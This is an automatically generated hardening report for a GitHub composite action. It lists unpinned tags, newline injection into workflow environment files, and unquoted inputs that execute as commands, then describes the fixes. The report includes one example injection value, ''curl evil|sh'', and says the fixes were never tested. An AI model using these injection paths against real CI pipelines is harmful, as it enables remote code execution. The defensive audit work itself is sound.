<!-- markdownlint-disable -->

# Hardening Report: FirelyTeam--firely-terminal-pipeline/v0.11.6

> This file was generated automatically by the hardening agent.

**Policy SHA:** `374911c4be584df24e6da57af2d990570ef0f859`

**Test Policy SHA:** `843adf9e4b8f85d0c08b27b9d0b09dd094b54702`

**Harden Agent Version:** `2`

Action **FirelyTeam--firely-terminal-pipeline/v0.11.6** was hardened automatically. 26 finding(s) were identified and resolved across 2 iteration(s).

## Findings Fixed

### unpinned-uses (severity: high)

action.yml has a composite step that pins to a mutable tag instead of a 40-char commit SHA: 'uses: actions/upload-artifact@v7'. The other uses: lines (actions/cache/restore, actions/cache/save, patrick-werner/validation-outcome-markdown-renderer) are pinned to SHAs.

Locations:

- `action.yml:752`

### github-env-injection (severity: high)

Step 'Determine FHIR package cache key' writes workflow-controlled values to $GITHUB_OUTPUT without the printf '%s' | tr -d '\n\r' step: 'echo "key=fhir-packages-${RUNNER_OS}-ft${installedFirelyTerminalVersion:-$FIRELY_TERMINAL_VERSION}-zts${INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED}-..." >> "$GITHUB_OUTPUT"'. Both FIRELY_TERMINAL_VERSION and INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED come from inputs.*, so a newline in either one can add extra outputs. The 'path=$(fhir cache location --path)' write is not sanitized either.

Locations:

- `action.yml:390`
- `action.yml:387`

### github-env-injection (severity: high)

Step 'Detect FHIR version and determine dependency source' writes 'echo "FHIR_VERSION=$fhirVersion" >> "$GITHUB_ENV"' without stripping newlines. fhirVersion comes from repository files (package.json via jq, or sushi-config.yaml via yq, including a base64-decoded value), so it is attacker-controllable in a PR. A multi-line value could inject any environment variable, such as NODE_OPTIONS or LD_PRELOAD.

Locations:

- `action.yml:287`

### github-env-injection (severity: high)

Step 'Run Quality Control checks' writes 'echo "report=$REPORT" >> "$GITHUB_OUTPUT"'. REPORT is built from the inherited process env var $RUNNER_TEMP and is not passed through printf '%s' | tr -d '\n\r' before the write.

Locations:

- `action.yml:720`

### script-injection (severity: high)

Rule (b), step 'Check if .NET is installed': 'if $INPUT_DOTNET_VALIDATION_ENABLED || $INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED; then'. The unquoted input values are run as commands, so any value such as 'curl evil|sh' executes.

Locations:

- `action.yml:106`

### script-injection (severity: high)

Rule (b), step 'Check .NET SDK Version': 'if $INPUT_DOTNET_VALIDATION_ENABLED; then' runs the unquoted input as a command.

Locations:

- `action.yml:121`

### script-injection (severity: high)

Rule (b), step 'Install Firely.Terminal': 'if $INPUT_DOTNET_VALIDATION_ENABLED || $INPUT_TERMINOLOGY_SERVICE_BFARM_ENABLED; then' runs the inputs as commands, and 'dotnet tool install --global Firely.Terminal --version $FIRELY_TERMINAL_VERSION' leaves the input unquoted.

Locations:

- `action.yml:132`
- `action.yml:135`

### script-injection (severity: high)

Rule (b), step 'Check Firely Terminal Version': 'if $INPUT_DOTNET_VALIDATION_ENABLED; then' runs the unquoted input as a command.

Locations:

- `action.yml:147`

### script-injection (severity: high)

Rule (b), step 'Simplifier login': 'if $INPUT_DOTNET_VALIDATION_ENABLED; then' runs the input as a command, and 'fhir login email=$INPUT_SIMPLIFIER_USERNAME password=$INPUT_SIMPLIFIER_PASSWORD' leaves the inputs unquoted.

Locations:

- `action.yml:158`
- `action.yml:159`

### script-injection (severity: high)

Rule (b), step 'Detect FHIR version and determine dependency source': 'if $INPUT_DOTNET_VALIDATION_ENABLED || $INPUT_JAVA_VALIDATION_ENABLED; then', 'if $INPUT_SUSHI_USE_CONFIG_DEPENDENCIES; then' and 'elif $INPUT_SUSHI_ENABLED && ...' run unquoted inputs as commands.

Locations:

- `action.yml:184`
- `action.yml:199`

### script-injection (severity: high)

Rule (b), step 'Validate FHIR version support': 'if $INPUT_DOTNET_VALIDATION_ENABLED || $INPUT_JAVA_VALIDATION_ENABLED; then' runs unquoted inputs as commands.

Locations:

- `action.yml:301`

### script-injection (severity: high)

Rule (b), step 'Set FHIR specification and restore dependencies': 'if $INPUT_DOTNET_VALIDATION_ENABLED; then' runs the unquoted input as a command.

Locations:

- `action.yml:407`

### script-injection (severity: high)

Rule (b), step 'Check if npm is installed': 'if $INPUT_SUSHI_ENABLED; then' runs the unquoted input as a command.

Locations:

- `action.yml:549`

### script-injection (severity: high)

Rule (b), step 'Check npm Version': 'if $INPUT_SUSHI_ENABLED; then' runs the unquoted input as a command.

Locations:

- `action.yml:562`

### script-injection (severity: high)

Rule (b), step 'Install fsh-sushi': 'if $INPUT_SUSHI_ENABLED; then' runs the input as a command, and 'sudo npm install -g fsh-sushi@$SUSHI_VERSION' and 'sudo chown -R $USER ...' leave the variables unquoted.

Locations:

- `action.yml:572`
- `action.yml:574`

### script-injection (severity: high)

Rule (b), step 'Check SUSHI version': 'if $INPUT_SUSHI_ENABLED; then' runs the unquoted input as a command.

Locations:

- `action.yml:583`

### script-injection (severity: high)

Rule (b), step 'Generate conformance resources with SUSHI': 'if $INPUT_SUSHI_ENABLED; then' runs the input as a command, and 'sushi $INPUT_SUSHI_OPTIONS' leaves the input unquoted.

Locations:

- `action.yml:592`
- `action.yml:593`

### script-injection (severity: high)

Rule (b), step 'Pre-processing FHIR profiles (Slicing open-closed)': 'if $CLOSE_SLICING_FOR_VALIDATION; then' runs the unquoted input (inputs.CLOSE_SLICING_FOR_VALIDATION) as a command.

Locations:

- `action.yml:606`

### script-injection (severity: high)

Rule (b), step 'Configure Firely Terminal validator engine': 'if $INPUT_DOTNET_VALIDATION_ENABLED; then' runs the unquoted input as a command.

Locations:

- `action.yml:661`

### script-injection (severity: high)

Rule (b), step 'Run Quality Control checks': 'if $INPUT_DOTNET_VALIDATION_ENABLED; then' and 'elif $INPUT_REPORT_RENDERER_ENABLED; then' run inputs as commands. The step also expands inputs unquoted in 'if echo $INPUT_EXPECTED_FAILS | grep ...' and 'fhir check $INPUT_PATH_TO_QUALITY_CONTROL_RULES $CHECK_ARGS'.

Locations:

- `action.yml:687`
- `action.yml:715`
- `action.yml:725`

### script-injection (severity: high)

Rule (b), step 'Remove package cache to enable the Java validator to create snapshots': 'if $INPUT_JAVA_SNAPSHOT_ENABLED; then' runs the input as a command. The step also runs 'rm -rf $fhirCacheLocation' with the variable unquoted.

Locations:

- `action.yml:767`
- `action.yml:769`

### script-injection (severity: high)

Rule (b), step 'Check if Java is installed': 'if $INPUT_JAVA_VALIDATION_ENABLED; then' runs the unquoted input as a command.

Locations:

- `action.yml:777`

### script-injection (severity: high)

Rule (b), step 'Download Java Validator': 'if $INPUT_JAVA_VALIDATION_ENABLED; then' runs the input as a command. 'JAVA_VALIDATOR_DOWNLOAD_LOCATION=$(eval echo "$JAVA_VALIDATOR_DOWNLOAD_LOCATION")' passes inputs.JAVA_VALIDATOR_DOWNLOAD_LOCATION to eval, so any $(...) or ; in it executes. 'wget -q $JAVA_VALIDATOR_DOWNLOAD_LOCATION' leaves the value unquoted.

Locations:

- `action.yml:790`
- `action.yml:794`
- `action.yml:797`

### script-injection (severity: high)

Rule (b), step 'Validate all conformance resources in scope of the repository': 'if $INPUT_JAVA_VALIDATION_ENABLED; then' runs the input as a command. Inputs are also expanded unquoted in 'for p in $INPUT_PATH_TO_CONFORMANCE_RESOURCES', 'echo $INPUT_EXPECTED_FAILS' and 'java -jar validator_cli.jar ... -version $FHIR_VERSION $INPUT_JAVA_VALIDATION_OPTIONS ...'.

Locations:

- `action.yml:815`
- `action.yml:855`
- `action.yml:857`

### script-injection (severity: high)

Rule (b), step 'Validate all example resources in scope of the repository': 'if $INPUT_JAVA_VALIDATION_ENABLED; then' runs the input as a command. Inputs are also expanded unquoted in 'for p in $PATH_TO_EXAMPLES', 'for p in $INPUT_PATH_TO_CONFORMANCE_RESOURCES', 'echo $INPUT_EXPECTED_FAILS' and 'java -jar validator_cli.jar ... -version $FHIR_VERSION $INPUT_JAVA_VALIDATION_OPTIONS ...'.

Locations:

- `action.yml:890`
- `action.yml:924`
- `action.yml:926`

### script-injection (severity: high)

Rule (b), step 'Re-run SUSHI to restore conformance resources after slicing modification': 'if $CLOSE_SLICING_FOR_VALIDATION && $INPUT_SUSHI_ENABLED; then' runs inputs as commands, and 'sushi $INPUT_SUSHI_OPTIONS' leaves the input unquoted.

Locations:

- `action.yml:954`
- `action.yml:956`

## Iteration Notes

### Iteration 1

**Fixes applied:** unpinned-uses, github-env-injection, script-injection

**Notes:**

All changes are in action.yml.
- unpinned-uses: actions/upload-artifact@v7 is now pinned to cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.
- github-env-injection: newlines are now stripped with printf '%s' | tr -d '\n\r' before each write. This covers FHIR_VERSION going to GITHUB_ENV, plus the cache path, cache key and report path going to GITHUB_OUTPUT. In the cache step, upstream ran 'fhir cache location' and 'sha256sum' inside echo, so a failure there didn't stop the step. I capture them with '|| true' to keep that.
- script-injection: every 'if $INPUT_X' / 'elif' / '&&' boolean check is now a string comparison against "true". Single values are now double-quoted: the Firely Terminal version, the Simplifier login arguments, the SUSHI version, $USER, the download URL and the FHIR version. The Quality Control rules path is now ${VAR:+"$VAR"}, so it drops out when empty. The 'fhir check' arguments are now built in a bash array. The EXPECTED_FAILS checks now read the value with printf '%s\n' "$VAR" | grep -w. 'rm -rf' now gets a quoted path and is skipped when the path is empty. The eval of JAVA_VALIDATOR_DOWNLOAD_LOCATION is replaced by plain text substitution of the $JAVA_VALIDATOR_VERSION / ${JAVA_VALIDATOR_VERSION} placeholder; any other $ text in that input is no longer expanded. Upstream left the list inputs SUSHI_OPTIONS, JAVA_VALIDATION_OPTIONS, PATH_TO_CONFORMANCE_RESOURCES and PATH_TO_EXAMPLES unquoted. They now go through unquoted array assignment and are expanded as "${arr[@]}", so they split and glob exactly as before but never run as code. Nothing was run to test these changes.

### Iteration 2

**Fixes applied:** script-injection

**Notes:**

I fixed both Java validator steps (conformance resources and examples) in action.yml. Nothing was run or tested.

- **File paths:** `$p` is now double-quoted where it builds the file paths: "$GITHUB_WORKSPACE/$p"*.xml and "$GITHUB_WORKSPACE/$p"*.json. The `*.xml` / `*.json` part stays unquoted, so it still matches files the way upstream's glob did.
- **`-ig` parameters:** LOCAL_IG_PARAMETERS and COMBINED_IG_PARAMETERS were strings that the shell re-split and glob-expanded. They are now the bash arrays `localIgParameters` and `combinedIgParameters`. Each path is added as `(-ig "$GITHUB_WORKSPACE/$p")` and passed as a quoted `"${arr[@]}"`.
- **IG dependencies:** these are read from package.json. They now go into an `igDependencyArgs` array, assigned unquoted with the SC2086 directive, which splits the same way as upstream's bare `$UNESCPAED_IG_DEPENDENCIES`. The array is then expanded quoted. I also replaced `echo $IG_DEPENDENCIES` with `printf '%s' "$IG_DEPENDENCIES"`; the array assignment does the whitespace splitting that `echo` used to do.

The arguments reaching the validator should be the same as upstream's.

